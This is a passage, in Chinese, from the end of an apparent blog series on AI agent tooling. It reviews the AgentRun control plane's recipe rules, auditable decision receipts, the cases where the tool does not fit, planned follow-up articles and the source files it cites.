AgentRun 的 recipe 设计之所以能成立，是因为它配了 5 条规则 + 6 个错误码。
只做 recipe 不做规则，等于让任何人写个 JSON 就能让你的服务器下载并运行任意二进制。

**这条"能力与约束成对出现"的规律值得记住**：它和 2026-11-27 那篇 AEGIS 的"Decision Receipt"、
2026-11-28 那篇 Chainloop 的"供应链证据"是同一个模式——
**给你的能力配一份可验证的凭据。**

**趋势三：决策可审计正在从"日志"升级为"凭据"。**
传统日志记的是"发生了什么"。receipt 记的是"**当时为什么这么选，包括它没看到什么**"。
`state_cut` 这个字段是分水岭：它记录了 provider 在发请求前偷偷砍掉的状态。
**能记录"缺失"的日志，才是审计意义上的日志。**

### 9.2 什么时候不该用 AgentRun 这一套

- **只有一个 Harness，且只跑一次** → 直接 `claude -p`，不要上控制面
- **团队不接受多一层进程** → 控制面本身是一个 server，是运维负担
- **需要 100% 确定底座行为** → 25 个 agent 里只有 2 个是 "clean fit"，
  10 个是 "fit if unverified facts hold"（事实未经真机验证），12 个直接 blocked。
  **这说明 AgentRun 自己也不保证底座行为一致**——它保证的是"我知道它哪里不一致"。

### 9.3 最后的判断

AgentRun 最有价值的不是那 5 条规则，也不是那个 journal，而是**它把"Harness 适配"这件事从
"写代码"降级成了"写数据 + 跑一遍测试"**。

这个降级听起来不大，但影响深远：
- 写代码 = 需要 review、需要维护、会腐化
- 写数据 = 可以被自动判定、可以机器验证、可以批量审查

**当"接一个 Agent"变成一个可以被 CI 门禁卡住的确定性操作时，
你才真正拥有了一个控制面，而不是一个胶水层。**

---

## 十、下一步：这一系列还会拆什么

已覆盖的 Harness Engineering 组件与视角：

| 组件 | 已发文章 | 视角 |
|---|---|---|
| Rule | agents-md、cc-sdd Steering | 声明式政策 |
| Skill | SkillOpt、Superpowers、SkillEvaluator | Skill 加载 / 训练 / 评测 |
| Sub-Agent | GoClaw、AGT 失败恢复、agency-swarm | 隔离 / 编排 / 失败恢复 |
| Workflow | LangGraph、LlamaIndex、Astron Agent、Dify | 调度模型 |
| Script | golangci-lint、pre-commit、LazyCodex | 硬门禁 |
| MCP | mcp-gateway、ToolHive、MCP Registry | 协议与托管 |
| **控制面 / 横切** | **AgentRun（本篇）**、vercel/eve、Agent Orchestrator | **多底座治理** |

下一轮候选（按互补优先）：

1. **AgentRun 的 `harness-check` 三阶段实测评分器** —— 怎么把"这个 agent 靠不靠谱"变成一个可自动执行的测试
2. **AgentRun 的 DSL 验证器 vs Dify / LangGraph 的调度模型** —— 干跑（不调模型跑一遍）这个手法值不值得抄
3. **Cosmonapse 的 Envelope Spec vs A2A 协议** —— 事件驱动无 orchestrator 的协议设计

---

## 附：本文引用的上游源码位置

| 机制 | 文件 | 关键符号 |
|---|---|---|
| Recipe 五规则 | `packages/serve/src/harness-recipe.ts` | `RECIPE_CODES` / `loadRecipe` / `AGENT_VARS` |
| Harness 事实 | `packages/serve/src/harness.ts` | `AdapterFacts` / `HARNESSES` / `RESERVED_HARNESS_IDS` |
| 实测评分器 | `packages/serve/src/harness-check.ts` | `HarnessCheckReport` / `CHECK_DEFAULT_CAP_USD` |
| 25 agent 评级 | `HARNESS-SCORECARD.md` | 2 clean / 10 fit-if / 1 workaround / 12 blocked |
| 接入手册 | `HARNESS.md`（62 KB） | recipe / module 两条路径 |
| 决策凭据 | `packages/dsl/src/decision-receipts.ts` | `DecisionReceipt` / `rederiveDecision` |
| 规范 JSON | `packages/dsl/src/recovery/canonical-hash.ts` | `canonicalHash` / `canonicalSha256` |
| 日志 | `packages/dsl/src/recovery/journal.ts` | `JournalRecord` / `openJournal` / `commit` |
| 恢复驱动 | `packages/dsl/src/recovery/driver.ts`（84 KB） | `recoveryBinding` / `routeTaken` |
| 干跑 | `packages/dsl/src/dry-run.ts` | `synthesizeInstance` / `SYNTHESIS_BUDGET` |
| 密钥名形状 | `packages/serve/src/secret-name.ts` | `keyShaped` / `SECRET_SEGMENTS` |

> **项目地址**：https://github.com/Parcha-ai/agentrun （1,379⭐ / Apache-2.0 / TypeScript + Go / 8,206 blobs / 2026-12-08 活跃）
